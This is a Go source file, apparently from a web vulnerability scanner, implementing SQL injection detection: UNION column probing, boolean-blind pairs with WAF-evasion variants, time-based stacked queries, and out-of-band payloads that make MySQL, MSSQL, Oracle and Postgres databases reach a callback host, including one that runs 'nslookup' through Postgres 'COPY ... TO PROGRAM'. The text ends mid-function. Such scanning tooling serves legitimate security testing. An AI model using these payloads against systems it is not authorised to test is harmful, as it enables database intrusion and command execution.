package modules

import (
	"context"
	"crypto/sha256"
	"encoding/binary"
	"fmt"
	"html"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"time"

	"github.com/akha-security/akca/engine/internal/evidencemarkers"
	"github.com/akha-security/akca/engine/internal/findingtext"
	"github.com/akha-security/akca/engine/internal/httpclient"
	"github.com/akha-security/akca/engine/internal/payloadgen"
	"github.com/akha-security/akca/engine/internal/timingblind"
	"github.com/akha-security/akca/engine/internal/verification"
)

const (
	sqliUnionMaxCols        = 15
	sqliOOBMaxProbePayloads = 3
)

var (
	unionSentinelRe  = regexp.MustCompile(`\b\d{6}\b`)
	unionScriptTagRe = regexp.MustCompile(`(?is)<(?:script|style)\b[^>]*>.*?</(?:script|style)>`)
	unionHTMLTagRe   = regexp.MustCompile(`(?s)<[^>]+>`)
)

func (r *Runner) discoverSQLiColumnCount(ctx context.Context, target ScanTarget, baseline httpclient.RequestResponse) int {
	baseBody := baseline.Response.Body
	best := 0
	boundaryFound := false
	orderByAttempted := 0
	unionNullAttempted := 0
	delivered := 0
	defer func() {
		r.emitSQLiCoverage("sqli_union_probe_coverage", target, map[string]interface{}{
			"order_by_attempted": orderByAttempted, "union_null_attempted": unionNullAttempted,
			"requests_delivered": delivered, "boundary_found": boundaryFound,
		})
	}()

	prefixes := []string{
		"' ORDER BY %d-- -",
		"' ORDER BY %d#",
		"1 ORDER BY %d-- -",
		"1 ORDER BY %d#",
		`" ORDER BY %d-- -`,
		`" ORDER BY %d#`,
	}

	// 1. Identify which prefix/comment format evaluates cleanly for column 1
	workingFmt := ""
	for _, pfx := range prefixes {
		if ctx.Err() != nil {
			break
		}
		orderByAttempted++
		probe := fmt.Sprintf(pfx, 1)
		attempt, ok := r.sqliBestAttempt(ctx, target, probe, baseBody)
		if !ok {
			continue
		}
		delivered++
		rr := attempt.RR.Response
		if rr.StatusCode < 500 && !sqliErrorInBody(rr.Body, baseBody) {
			workingFmt = pfx
			best = 1
			break
		}
	}

	// 2. If a clean prefix was found, iterate up to max columns using that prefix
	if workingFmt != "" {
		probeOrderBy := func(n int) (clean bool, deliveredOK bool) {
			if ctx.Err() != nil {
				return false, false
			}
			orderByAttempted++
			payload := fmt.Sprintf(workingFmt, n)
			attempt, ok := r.sqliBestAttempt(ctx, target, payload, baseBody)
			if !ok {
				return false, false
			}
			delivered++
			rr := attempt.RR.Response
			if rr.StatusCode >= 500 || sqliErrorInBody(rr.Body, baseBody) {
				return false, true
			}
			return true, true
		}

		lastClean := 1
		firstError := 0
		probed := map[int]struct{}{1: {}}
		for _, n := range []int{2, 4, 8, sqliUnionMaxCols} {
			if n <= lastClean {
				continue
			}
			if _, exists := probed[n]; exists {
				continue
			}
			probed[n] = struct{}{}
			clean, deliveredOK := probeOrderBy(n)
			if !deliveredOK {
				continue
			}
			if !clean {
				firstError = n
				boundaryFound = true
				break
			}
			lastClean = n
			best = n
		}
		for low, high := lastClean+1, firstError-1; firstError > 0 && low <= high; {
			mid := low + (high-low)/2
			if _, exists := probed[mid]; exists {
				low = mid + 1
				continue
			}
			probed[mid] = struct{}{}
			clean, deliveredOK := probeOrderBy(mid)
			if !deliveredOK {
				high = mid - 1
				continue
			}
			if clean {
				best = mid
				low = mid + 1
			} else {
				boundaryFound = true
				high = mid - 1
			}
		}
		if best > 0 && boundaryFound {
			return best
		}
	}

	// Fallback: UNION SELECT NULL iteration
	best = 0
	boundaryFound = false
	unionPrefixes := []struct {
		prefix string
		suffix string
	}{
		{"'", "-- -"},
		{"'", "#"},
		{"1", "-- -"},
		{"1", "#"},
		{`"`, "-- -"},
		{`"`, "#"},
	}
	// If a working format was already identified in ORDER BY, reuse its prefix/suffix
	if workingFmt != "" {
		for _, up := range unionPrefixes {
			if strings.HasPrefix(workingFmt, up.prefix) && strings.HasSuffix(workingFmt, up.suffix) {
				unionPrefixes = []struct {
					prefix string
					suffix string
				}{up}
				break
			}
		}
	}
	maxFallbackCols := sqliUnionMaxCols
	if len(unionPrefixes) > 2 {
		maxFallbackCols = 8
	}
	for n := 1; n <= maxFallbackCols; n++ {
		if ctx.Err() != nil {
			break
		}
		cols := make([]string, n)
		for i := range cols {
			cols[i] = "NULL"
		}
		var found bool
		for _, up := range unionPrefixes {
			payload := fmt.Sprintf("%s UNION SELECT %s%s", up.prefix, strings.Join(cols, ","), up.suffix)
			unionNullAttempted++
			attempt, ok := r.sqliBestAttempt(ctx, target, payload, baseBody)
			if !ok {
				continue
			}
			delivered++
			rr := attempt.RR.Response
			if rr.StatusCode >= 500 || sqliErrorInBody(rr.Body, baseBody) {
				boundaryFound = best > 0
				found = true
				break
			}
		}
		if found {
			break
		}
		best = n
	}
	if boundaryFound {
		return best
	}
	return 0
}

func (r *Runner) unionSQLiProbe(ctx context.Context, target ScanTarget, baseline httpclient.RequestResponse) []ModuleFinding {
	colCount := r.discoverSQLiColumnCount(ctx, target, baseline)
	if colCount <= 0 {
		return nil
	}
	primarySentinels := unionSentinelSet(r.scanID, target, "primary")
	secondarySentinels := unionSentinelSet(r.scanID, target, "secondary")

	boundaries := []struct {
		prefix string
		suffix string
	}{
		{"'", "-- -"},
		{"'", "#"},
		{`"`, "-- -"},
		{`"`, "#"},
		{"1", "-- -"},
		{"1", "#"},
	}

	for _, b := range boundaries {
		value := buildUnionPayloadWithPrefix(colCount, primarySentinels, b.prefix, b.suffix)
		p := payloadgen.Payload{
			Value: value, VulnClass: "sqli", Variant: "union_enum", Family: "sqli",
			ExpectedSignal: "union_signal", Priority: 80, BudgetCost: 3,
		}
		attempt, ok := r.sqliBestAttempt(ctx, target, value, baseline.Response.Body)
		if !ok {
			continue
		}
		rr := attempt.RR
		probeTarget := attempt.Target
		if probeTarget.EndpointURL == "" {
			probeTarget = target
		}
		if !unionSignalConfirmed(value, rr.Response.Body, baseline.Response.Body) {
			continue
		}

		controlValue := b.prefix + ` UNXON SELXCT ` + buildUnionPayloadWithPrefix(colCount, primarySentinels, "", b.suffix)
		controlRR, err := r.probeForModule(ctx, "sqli", probeTarget, controlValue)
		if err != nil || unionVisibleMarkerCount(controlRR.Response.Body, primarySentinels) > 0 {
			continue
		}

		secondaryValue := buildUnionPayloadWithPrefix(colCount, secondarySentinels, b.prefix, b.suffix)
		secondaryRR, err := r.probeForModule(ctx, "sqli", probeTarget, secondaryValue)
		if err != nil || secondaryRR.Response.StatusCode != rr.Response.StatusCode ||
			isInfrastructureError(secondaryRR.Response.StatusCode) ||
			!unionSignalConfirmed(secondaryValue, secondaryRR.Response.Body, baseline.Response.Body) ||
			!unionResponsesConsistent(rr.Response.Body, primarySentinels, secondaryRR.Response.Body, secondarySentinels) {
			continue
		}

		f := r.verifyAndBuild(ctx, "sqli", probeTarget, p, baseline, rr, "union_signal", false, false, "", "")
		if f != nil {
			f.Description += " Confirmed with an independent UNION sentinel set; a non-SQL reflection control did not reproduce the markers."
			f.Evidence.Verification.UpgradeReasons = append(f.Evidence.Verification.UpgradeReasons,
				"union_independent_sentinel_confirmed", "union_reflection_control_clean")
			var out []ModuleFinding
			if r.recordFinding(ctx, &out, f, "sqli", "union_signal") {
				return out
			}
			return nil
		}
	}
	return nil
}
func buildUnionLexicalControl(colCount int, sentinels []string) string {
	if colCount < len(sentinels) {
		colCount = len(sentinels)
	}
	cols := make([]string, colCount)
	for i := range cols {
		cols[i] = "NULL"
	}
	for i, sentinel := range sentinels {
		cols[colCount-len(sentinels)+i] = sentinel
	}
	// Same quote, spacing, comma, comment and numeric-token shape as the UNION
	// probe, but deliberately invalid SQL keywords.
	return `' UNXON SELXCT ` + strings.Join(cols, ",") + `-- -`
}

func unionSentinelSet(scanID string, target ScanTarget, label string) []string {
	seed := scanID + "|" + target.EndpointURL + "|" + target.Parameter + "|" + target.Location + "|" + label
	sum := sha256.Sum256([]byte(seed))
	out := make([]string, 0, 3)
	seen := map[uint32]struct{}{}
	for i := 0; i < 3; i++ {
		value := uint32(600000) + binary.BigEndian.Uint32(sum[i*4:(i+1)*4])%400000
		for {
			if _, exists := seen[value]; !exists {
				break
			}
			value = 600000 + (value-599999)%400000
		}
		seen[value] = struct{}{}
		out = append(out, fmt.Sprintf("%06d", value))
	}
	return out
}

func buildUnionPayload(colCount int, sentinels []string) string {
	return buildUnionPayloadWithPrefix(colCount, sentinels, "'", "-- -")
}

func buildUnionPayloadWithPrefix(colCount int, sentinels []string, quotePrefix, commentSuffix string) string {
	if colCount < len(sentinels) {
		colCount = len(sentinels)
	}
	cols := make([]string, colCount)
	for i := range cols {
		cols[i] = "NULL"
	}
	for i, sentinel := range sentinels {
		cols[colCount-len(sentinels)+i] = sentinel
	}
	return quotePrefix + ` UNION SELECT ` + strings.Join(cols, ",") + commentSuffix
}

func unionSignalConfirmed(payload, body, baseline string) bool {
	markers := unionSentinelRe.FindAllString(payload, -1)
	if len(markers) < 3 || likelyUnionReflection(payload, body) {
		return false
	}
	visible := unionVisibleText(body)
	baseVisible := unionVisibleText(baseline)
	for _, marker := range markers {
		if !containsStandaloneDigits(visible, marker) || containsStandaloneDigits(baseVisible, marker) {
			return false
		}
	}
	return true
}

func likelyUnionReflection(payload, body string) bool {
	decoded := []string{body, html.UnescapeString(body)}
	if value, err := url.QueryUnescape(body); err == nil {
		decoded = append(decoded, value)
	}
	forms := []string{payload, html.EscapeString(payload), url.QueryEscape(payload), url.PathEscape(payload)}
	for _, candidate := range decoded {
		lower := strings.ToLower(candidate)
		for _, form := range forms {
			if form != "" && strings.Contains(lower, strings.ToLower(form)) {
				return true
			}
		}
	}
	visibleLower := strings.ToLower(unionVisibleText(body))
	return strings.Contains(visibleLower, "union select") &&
		unionVisibleMarkerCount(visibleLower, unionSentinelRe.FindAllString(payload, -1)) >= 3
}

func unionVisibleText(body string) string {
	body = unionScriptTagRe.ReplaceAllString(body, " ")
	body = unionHTMLTagRe.ReplaceAllString(body, " ")
	return strings.Join(strings.Fields(html.UnescapeString(body)), " ")
}

func unionVisibleMarkerCount(body string, markers []string) int {
	visible := unionVisibleText(body)
	hits := 0
	for _, marker := range markers {
		if containsStandaloneDigits(visible, marker) {
			hits++
		}
	}
	return hits
}

func containsStandaloneDigits(body, marker string) bool {
	start := 0
	for {
		idx := strings.Index(body[start:], marker)
		if idx < 0 {
			return false
		}
		idx += start
		leftOK := idx == 0 || body[idx-1] < '0' || body[idx-1] > '9'
		end := idx + len(marker)
		rightOK := end == len(body) || body[end] < '0' || body[end] > '9'
		if leftOK && rightOK {
			return true
		}
		start = idx + 1
	}
}

func unionResponsesConsistent(primary string, primaryMarkers []string, secondary string, secondaryMarkers []string) bool {
	normalize := func(body string, markers []string) string {
		body = unionVisibleText(body)
		for _, marker := range markers {
			body = strings.ReplaceAll(body, marker, "<UNION_VALUE>")
		}
		return normalizeVolatileFields(body)
	}
	left := normalize(primary, primaryMarkers)
	right := normalize(secondary, secondaryMarkers)
	return left != "" && right != "" && bodyDiffRatio(left, right) <= 0.15
}

func sqliOOBPayloads(oastURL, dbHint string) []payloadgen.Payload {
	host := oastHostFromURL(oastURL)
	if host == "" {
		return nil
	}
	token := strings.Split(host, ".")[0]
	domain := host
	if idx := strings.Index(host, "."); idx >= 0 {
		domain = host[idx+1:]
	}
	db := strings.ToLower(dbHint)
	type probe struct {
		variant, value string
		priority       int
	}
	build := func(variant, tmpl string, prio int) probe {
		v := strings.NewReplacer("{host}", host, "{token}", token, "{domain}", domain).Replace(tmpl)
		return probe{variant: variant, value: v, priority: prio}
	}
	var probes []probe
	seenVariants := map[string]struct{}{}
	addProbe := func(p probe) {
		key := p.variant + "|" + p.value
		if _, ok := seenVariants[key]; ok {
			return
		}
		seenVariants[key] = struct{}{}
		probes = append(probes, p)
	}
	addMySQL := func() {
		addProbe(build("mysql_load_file", `' AND (SELECT LOAD_FILE(CONCAT(0x5c5c5c5c,'{token}.{domain}','\\a')))-- -`, 78))
		addProbe(build("mysql_load_file_ver", `' AND (SELECT LOAD_FILE(CONCAT(0x5c5c5c5c,(SELECT VERSION()),0x2e,'{token}.{domain}','\\a')))-- -`, 76))
		addProbe(build("mysql_load_data_dns", `'; LOAD DATA INFILE '\\\\{token}.{domain}\\a' INTO TABLE mysql.user-- -`, 74))
		addProbe(build("mysql_select_outfile_dns", `'; SELECT 1 INTO OUTFILE '\\\\{token}.{domain}\\a'-- -`, 73))
	}
	addMSSQL := func() {
		addProbe(build("mssql_xp_dirtree", `'; EXEC master..xp_dirtree '\\{token}.{domain}\a'-- -`, 77))
	}
	addOracle := func() {
		addProbe(build("oracle_utl_http", `' AND 1=(SELECT COUNT(*) FROM dual WHERE 1=UTL_INADDR.GET_HOST_ADDRESS('{token}.{domain}'))-- -`, 75))
	}
	addPostgres := func() {
		addProbe(build("postgres_copy", `'; COPY (SELECT '') TO PROGRAM 'nslookup {token}.{domain}'-- -`, 70))
	}
	switch {
	case strings.Contains(db, "mysql") || strings.Contains(db, "maria"):
		addMySQL()
	case strings.Contains(db, "mssql") || strings.Contains(db, "sql server"):
		addMSSQL()
	case strings.Contains(db, "oracle"):
		addOracle()
	case strings.Contains(db, "postgres"):
		addPostgres()
	default:
		addMySQL()
		addMSSQL()
		addOracle()
		addPostgres()
	}
	out := make([]payloadgen.Payload, 0, len(probes))
	for _, pr := range probes {
		out = append(out, payloadgen.Payload{
			Value: pr.value, VulnClass: "sqli", Variant: pr.variant, Family: "sqli",
			ExpectedSignal: "oob_sqli", Priority: pr.priority, BudgetCost: 3,
			VerificationStrategy: "oast_callback", NoiseLevel: "high",
		})
	}
	return out
}

func (r *Runner) runSQLiOOB(ctx context.Context, target ScanTarget) []ModuleFinding {
	if !r.cfg.EnableOAST {
		return nil
	}
	if !isLikelySQLiParam(target.Parameter) {
		return nil
	}
	if r.oast == nil {
		r.emitOnce("sqli_oast_listener_unavailable", "coverage_gap", "SQLi OOB coverage unavailable because OAST listener is not running", map[string]interface{}{
			"module": "sqli", "endpoint": target.EndpointURL, "parameter": target.Parameter,
		})
		return nil
	}
	oastURL := strings.TrimSpace(r.oastURL(ctx, "sqli-oob-"+target.Parameter, target, "sqli"))
	if oastURL == "" {
		r.emitOnce("sqli_oast_url_unavailable", "coverage_gap", "SQLi OOB URL generation failed", map[string]interface{}{
			"module": "sqli", "endpoint": target.EndpointURL, "parameter": target.Parameter,
		})
		return nil
	}
	dbHint := r.techDatabaseHint(target.EndpointURL)
	attempted := 0
	sent := 0
	available := sqliOOBPayloads(oastURL, dbHint)
	for _, p := range available {
		if ctx.Err() != nil {
			break
		}
		if attempted >= sqliOOBMaxProbePayloads {
			break
		}
		attempted++
		if r.sendOASTProbe(ctx, target, p.Value) {
			sent++
		}
	}
	_ = r.emit("sqli_oast_probe_coverage", "SQLi OOB probe coverage recorded", map[string]interface{}{
		"scan_id": r.scanID, "endpoint": target.EndpointURL, "parameter": target.Parameter,
		"probes_sent": sent, "payloads_attempted": attempted, "payloads_available": len(available), "db_hint": dbHint,
	})
	return nil
}

func (r *Runner) stackedSQLiProbe(ctx context.Context, target ScanTarget, baseline httpclient.RequestResponse,
	timingBase timingblind.Baseline, sleepSec int, dbHint string) []ModuleFinding {

	var payloads []string
	if strings.Contains(strings.ToLower(dbHint), "postgres") {
		payloads = append(payloads, fmt.Sprintf(`'; SELECT pg_sleep(%d)-- -`, sleepSec))
	} else if strings.Contains(strings.ToLower(dbHint), "mssql") || strings.Contains(strings.ToLower(dbHint), "sql server") {
		payloads = append(payloads, fmt.Sprintf(`'; WAITFOR DELAY '0:0:%d'-- -`, sleepSec))
	} else if strings.Contains(strings.ToLower(dbHint), "mysql") || strings.Contains(strings.ToLower(dbHint), "maria") {
		payloads = append(payloads, fmt.Sprintf(`'; SELECT SLEEP(%d)-- -`, sleepSec))
	} else {
		payloads = []string{
			fmt.Sprintf(`'; SELECT SLEEP(%d)-- -`, sleepSec),
			fmt.Sprintf(`'; SELECT pg_sleep(%d)-- -`, sleepSec),
			fmt.Sprintf(`'; WAITFOR DELAY '0:0:%d'-- -`, sleepSec),
		}
	}

	for _, sleepPayload := range payloads {
		if ok, delayMs, samples, zeroSamples := r.sqliTimingVerified(ctx, target, sleepPayload, dbHint, timingBase, sleepSec); ok {
			p := payloadgen.Payload{
				Value: sleepPayload, VulnClass: "sqli", Variant: "stacked_timing", Family: "sqli",
				ExpectedSignal: "stacked_timing", Priority: 74, BudgetCost: 3,
			}
			attempt, ok := r.sqliBestAttempt(ctx, target, sleepPayload, baseline.Response.Body)
			if ok {
				f := r.buildSQLiFinding(ctx, attempt.Target, p, baseline, attempt.RR, "stacked_timing", "", delayMs, timingBase, sleepSec, samples, zeroSamples)
				if f != nil {
					var out []ModuleFinding
					if r.recordFinding(ctx, &out, f, "sqli", "stacked_timing") {
						return out
					}
					return nil
				}
			}
		}
	}
	// SELECT 1/SELECT 2 body differences are not proof of stacked execution;
	// reflected input, validation messages and WAF templates produce the same
	// pattern. Stacked SQLi is published only through the paired timing path
	// above (or a correlated OAST callback handled separately).
	return nil
}

type sqliBooleanPair struct {
	trueVal, falseVal             string
	secondTrueVal, secondFalseVal string
	variant                       string
}

type runtimeSQLiBooleanPair struct {
	sqliBooleanPair
	encoding  string
	wafVendor string
}

func sqliBooleanPairs(scanID string, target ScanTarget) []sqliBooleanPair {
	seed := sha256.Sum256([]byte(scanID + "|" + target.EndpointURL + "|" + target.Parameter + "|boolean-pair"))
	left := 10000 + int(binary.BigEndian.Uint32(seed[:4])%80000)
	right := left + 1 + int(binary.BigEndian.Uint32(seed[4:8])%97)
	left2 := left + 101 + int(binary.BigEndian.Uint32(seed[8:12])%503)
	right2 := left2 + 1 + int(binary.BigEndian.Uint32(seed[12:16])%97)
	baseVal := nativeTargetValue(target)
	if baseVal == "" {
		baseVal = "1"
	}
	pairs := []sqliBooleanPair{
		{
			fmt.Sprintf(`-1' OR %d*%d=%d -- `, left%17+2, right%19+2, (left%17+2)*(right%19+2)),
			fmt.Sprintf(`-1' OR %d*%d=%d -- `, left%17+2, right%19+2, (left%17+2)*(right%19+2)+1),
			fmt.Sprintf(`-1' OR %d*%d=%d -- `, left2%17+2, right2%19+2, (left2%17+2)*(right2%19+2)),
			fmt.Sprintf(`-1' OR %d*%d=%d -- `, left2%17+2, right2%19+2, (left2%17+2)*(right2%19+2)+1),
			"boolean_auth_arithmetic_or",
		},
		{
			fmt.Sprintf(`%s' AND '%d'='%d'-- -`, baseVal, left, left), fmt.Sprintf(`%s' AND '%d'='%d'-- -`, baseVal, left, right),
			fmt.Sprintf(`%s' AND '%d'='%d'-- -`, baseVal, left2, left2), fmt.Sprintf(`%s' AND '%d'='%d'-- -`, baseVal, left2, right2),
			"boolean_single_quote_and",
		},
		{
			fmt.Sprintf(`%s' AND '%d'='%d'#`, baseVal, left, left), fmt.Sprintf(`%s' AND '%d'='%d'#`, baseVal, left, right),
			fmt.Sprintf(`%s' AND '%d'='%d'#`, baseVal, left2, left2), fmt.Sprintf(`%s' AND '%d'='%d'#`, baseVal, left2, right2),
			"boolean_single_quote_hash",
		},
		{
			fmt.Sprintf(`%s" AND "%d"="%d"-- -`, baseVal, left, left), fmt.Sprintf(`%s" AND "%d"="%d"-- -`, baseVal, left, right),
			fmt.Sprintf(`%s" AND "%d"="%d"-- -`, baseVal, left2, left2), fmt.Sprintf(`%s" AND "%d"="%d"-- -`, baseVal, left2, right2),
			"boolean_double_quote_and",
		},
		{
			fmt.Sprintf(`%s" AND "%d"="%d"#`, baseVal, left, left), fmt.Sprintf(`%s" AND "%d"="%d"#`, baseVal, left, right),
			fmt.Sprintf(`%s" AND "%d"="%d"#`, baseVal, left2, left2), fmt.Sprintf(`%s" AND "%d"="%d"#`, baseVal, left2, right2),
			"boolean_double_quote_hash",
		},
		{
			fmt.Sprintf(`%s AND %d=%d`, baseVal, left, left), fmt.Sprintf(`%s AND %d=%d`, baseVal, left, right),
			fmt.Sprintf(`%s AND %d=%d`, baseVal, left2, left2), fmt.Sprintf(`%s AND %d=%d`, baseVal, left2, right2),
			"boolean_numeric_and_direct",
		},
		{
			fmt.Sprintf(`%s AND %d=%d-- -`, baseVal, left, left), fmt.Sprintf(`%s AND %d=%d-- -`, baseVal, left, right),
			fmt.Sprintf(`%s AND %d=%d-- -`, baseVal, left2, left2), fmt.Sprintf(`%s AND %d=%d-- -`, baseVal, left2, right2),
			"boolean_numeric_and",
		},
		{
			fmt.Sprintf(`%s%%' AND '%d'='%d'-- -`, baseVal, left, left), fmt.Sprintf(`%s%%' AND '%d'='%d'-- -`, baseVal, left, right),
			fmt.Sprintf(`%s%%' AND '%d'='%d'-- -`, baseVal, left2, left2), fmt.Sprintf(`%s%%' AND '%d'='%d'-- -`, baseVal, left2, right2),
			"boolean_like_percent_comment",
		},
		{
			fmt.Sprintf(`%s%%' AND %d=%d AND '%%'='`, baseVal, left, left), fmt.Sprintf(`%s%%' AND %d=%d AND '%%'='`, baseVal, left, right),
			fmt.Sprintf(`%s%%' AND %d=%d AND '%%'='`, baseVal, left2, left2), fmt.Sprintf(`%s%%' AND %d=%d AND '%%'='`, baseVal, left2, right2),
			"boolean_like_percent_closed",
		},
		{
			fmt.Sprintf(`%s%%' AND %d*%d=%d AND 'akca%d'!='akca%d%%`, baseVal, left%13+2, right%11+2, (left%13+2)*(right%11+2), left, left),
			fmt.Sprintf(`%s%%' AND %d*%d=%d AND 'akca%d'!='akca%d%%`, baseVal, left%13+2, right%11+2, (left%13+2)*(right%11+2)+1, left, left),
			fmt.Sprintf(`%s%%' AND %d*%d=%d AND 'akca%d'!='akca%d%%`, baseVal, left2%13+2, right2%11+2, (left2%13+2)*(right2%11+2), left2, left2),
			fmt.Sprintf(`%s%%' AND %d*%d=%d AND 'akca%d'!='akca%d%%`, baseVal, left2%13+2, right2%11+2, (left2%13+2)*(right2%11+2)+1, left2, left2),
			"boolean_like_percent_balanced",
		},
		{
			fmt.Sprintf(`%s' AND %d=%d/*`, baseVal, left, left), fmt.Sprintf(`%s' AND %d=%d/*`, baseVal, left, right),
			fmt.Sprintf(`%s' AND %d=%d/*`, baseVal, left2, left2), fmt.Sprintf(`%s' AND %d=%d/*`, baseVal, left2, right2),
			"boolean_single_quote_slash_comment",
		},
		{
			fmt.Sprintf(`%s') AND ('%d'='%d'-- -`, baseVal, left, left), fmt.Sprintf(`%s') AND ('%d'='%d'-- -`, baseVal, left, right),
			fmt.Sprintf(`%s') AND ('%d'='%d'-- -`, baseVal, left2, left2), fmt.Sprintf(`%s') AND ('%d'='%d'-- -`, baseVal, left2, right2),
			"boolean_parenthesized_and",
		},
		{
			fmt.Sprintf(`99999' OR '%d'='%d'-- -`, left, left), fmt.Sprintf(`%s' AND '%d'='%d'-- -`, baseVal, left, right),
			fmt.Sprintf(`99999' OR '%d'='%d'-- -`, left2, left2), fmt.Sprintf(`%s' AND '%d'='%d'-- -`, baseVal, left2, right2),
			"boolean_auth_or",
		},
		{
			fmt.Sprintf(`%s AND %d>%d-- -`, baseVal, left, right), fmt.Sprintf(`%s AND %d>%d-- -`, baseVal, left, left),
			fmt.Sprintf(`%s AND %d>%d-- -`, baseVal, left2, right2), fmt.Sprintf(`%s AND %d>%d-- -`, baseVal, left2, left2),
			"boolean_comparison_gt",
		},
		{
			fmt.Sprintf(`' OR '%d'='%d'-- -`, left, left), fmt.Sprintf(`' OR '%d'='%d'-- -`, left, right),
			fmt.Sprintf(`' OR '%d'='%d'-- -`, left2, left2), fmt.Sprintf(`' OR '%d'='%d'-- -`, left2, right2),
			"boolean_single_quote_or",
		},
		{
			fmt.Sprintf(`XOR %d=%d-- -`, left, left), fmt.Sprintf(`XOR %d=%d-- -`, left, right),
			fmt.Sprintf(`XOR %d=%d-- -`, left2, left2), fmt.Sprintf(`XOR %d=%d-- -`, left2, right2),
			"boolean_xor_leading",
		},
	}
	if isNumericTargetValue(target) {
		var numPairs []sqliBooleanPair
		var otherPairs []sqliBooleanPair
		for _, p := range pairs {
			if strings.Contains(p.variant, "numeric") || strings.Contains(p.variant, "comparison") {
				numPairs = append(numPairs, p)
			} else {
				otherPairs = append(otherPairs, p)
			}
		}
		return append(numPairs, otherPairs...)
	}
	return pairs
}

func (r *Runner) sqliBooleanPairsWithWAF(target ScanTarget) []runtimeSQLiBooleanPair {
	basePairs := sqliBooleanPairs(r.scanID, target)
	hints := r.wafHintsForTarget(target)
	out := make([]runtimeSQLiBooleanPair, 0, len(basePairs)*2)
	for _, pair := range basePairs {
		out = append(out, runtimeSQLiBooleanPair{sqliBooleanPair: pair})
		sets := r.runtimeSQLiWAFVariantSetsWithHints(target, []string{
			pair.trueVal, pair.falseVal, pair.secondTrueVal, pair.secondFalseVal,
		}, hints)
		for _, set := range sets {
			if len(set.Values) != 4 {
				continue
			}
			out = append(out, runtimeSQLiBooleanPair{
				sqliBooleanPair: sqliBooleanPair{
					trueVal: set.Values[0], falseVal: set.Values[1],
					secondTrueVal: set.Values[2], secondFalseVal: set.Values[3],
					variant: pair.variant + "_waf_" + set.Encoding,
				},
				encoding: set.Encoding, wafVendor: set.Vendor,
			})
		}
	}
	return out
}

func (r *Runner) booleanBlindSQLiProbe(ctx context.Context, target ScanTarget, baseline httpclient.RequestResponse) []ModuleFinding {
	pairs := r.sqliBooleanPairsWithWAF(target)
	pairsAttempted, requestsDelivered, candidatePairs := 0, 0, 0
	defer func() {
		r.emitSQLiCoverage("sqli_boolean_probe_coverage", target, map[string]interface{}{
			"pairs_available": len(pairs), "pairs_attempted": pairsAttempted,
			"requests_delivered": requestsDelivered, "candidate_pairs": candidatePairs,
			"verification_skipped": false,
		})
	}()

	for _, pair := range pairs {
		if strings.Contains(pair.variant, "boolean_numeric_") && !isNumericTargetValue(target) {
			continue
		}
		if ctx.Err() != nil {
			break
		}
		pairsAttempted++
		falseAttempt, okF := r.sqliBestAttempt(ctx, target, pair.falseVal, baseline.Response.Body)
		if !okF {
			continue
		}
		requestsDelivered++
		falseRR := falseAttempt.RR.Response

		trueAttempt, okT := r.sqliBestAttempt(ctx, target, pair.trueVal, baseline.Response.Body)
		if !okT {
			continue
		}
		requestsDelivered++
		trueRR := trueAttempt.RR.Response

		signal := "boolean_pair_confirmed"
		if !booleanPairConfirmed(baseline.Response, trueRR, falseRR, pair.trueVal, pair.falseVal) {
			continue
		}
		candidatePairs++

		orientation := booleanPairOrientation(baseline.Response.Body, trueRR.Body, falseRR.Body)
		p := payloadgen.Payload{
			Value: pair.trueVal, VulnClass: "sqli", Variant: pair.variant, ExpectedSignal: signal,
			Family: "sqli", Encoding: pair.encoding, WAFAdapted: pair.encoding != "", WAFVendor: pair.wafVendor,
		}
		if pair.encoding != "" {
			p.Technique = payloadgen.TechniqueWAFMutation
			p.Mutations = []payloadgen.MutationSpec{{Layer: "waf", Technique: pair.encoding}}
		}
		if !sqliSignalConfirmed(p, trueRR.Body, baseline.Response.Body, signal) {
			continue
		}
		// A stable 2xx/404 (or 2xx/400) split is a common REST boolean oracle.
		// Only reject when both branches are errors relative to a successful
		// baseline; the alternating replay below still has to reproduce the split.
		if trueRR.StatusCode >= 400 && falseRR.StatusCode >= 400 && baseline.Response.StatusCode < 400 {
			continue
		}

		// Alternating replay: both the true and false branches must reproduce on
		// the same native injection surface. This rejects dynamic/cache/WAF pages.
		falseReplay, err := r.probeForModule(ctx, "sqli", trueAttempt.Target, pair.falseVal)
		if err != nil {
			continue
		}
		trueReplay, err := r.probeForModule(ctx, "sqli", trueAttempt.Target, pair.trueVal)
		if err != nil || !booleanPairConfirmed(baseline.Response, trueReplay.Response, falseReplay.Response, pair.trueVal, pair.falseVal) ||
			!sqliBodiesEquivalent(trueRR.Body, trueReplay.Response.Body) ||
			!sqliBodiesEquivalent(falseRR.Body, falseReplay.Response.Body) {
			continue
		}

		// A second operand set in the same quote/context family must reproduce
		// the same branch orientation.
		secondTrue, err := r.probeForModule(ctx, "sqli", trueAttempt.Target, pair.secondTrueVal)
		if err != nil {
			continue
		}
		secondFalse, err := r.probeForModule(ctx, "sqli", trueAttempt.Target, pair.secondFalseVal)
		if err != nil || !booleanPairConfirmed(baseline.Response, secondTrue.Response, secondFalse.Response,
			pair.secondTrueVal, pair.secondFalseVal) ||
			orientation == 0 ||
			orientation !=
				booleanPairOrientation(baseline.Response.Body, secondTrue.Response.Body, secondFalse.Response.Body) {
			continue
		}

		// Equality-only filtering can imitate two stable operand pairs without
		// executing SQL. Reverse the comparator and operands: the same logical
		// truth must still produce the same response on both branches.
		complementTrue, complementFalse, complementary := sqliComplementaryPair(pair.sqliBooleanPair)
		if !complementary {
			continue
		}
		complementTrueRR, err := r.probeForModule(ctx, "sqli", trueAttempt.Target, complementTrue)
		if err != nil {
			continue
		}
		complementFalseRR, err := r.probeForModule(ctx, "sqli", trueAttempt.Target, complementFalse)
		if err != nil || !booleanPairConfirmed(baseline.Response, complementTrueRR.Response, complementFalseRR.Response, complementTrue, complementFalse) ||
			booleanResponseHash(complementTrueRR.Response.Body) != booleanResponseHash(trueRR.Body) ||
			booleanResponseHash(complementFalseRR.Response.Body) != booleanResponseHash(falseRR.Body) {
			continue
		}

		// Replaying the native value is the reliable clean control. Deliberately
		// corrupting SQL keywords (OR->XR, AND->XND) creates a database syntax
		// error on genuinely injectable endpoints and used to suppress exactly
		// the findings this proof is intended to validate.
		controlValue := nativeTargetValue(trueAttempt.Target)
		if controlValue == "" {
			controlValue = nativeTargetValue(target)
		}
		if controlValue == "" {
			controlValue = "1"
		}
		controlRR, err := r.probeForModule(ctx, "sqli", trueAttempt.Target, controlValue)
		if err != nil || !usableBooleanSQLiResponseForBaseline(controlRR.Response, baseline.Response.StatusCode) {
			continue
		}
		matchesBase := bodyDiffRatio(normalizeVolatileFields(baseline.Response.Body),
			normalizeVolatileFields(controlRR.Response.Body)) <= 0.08
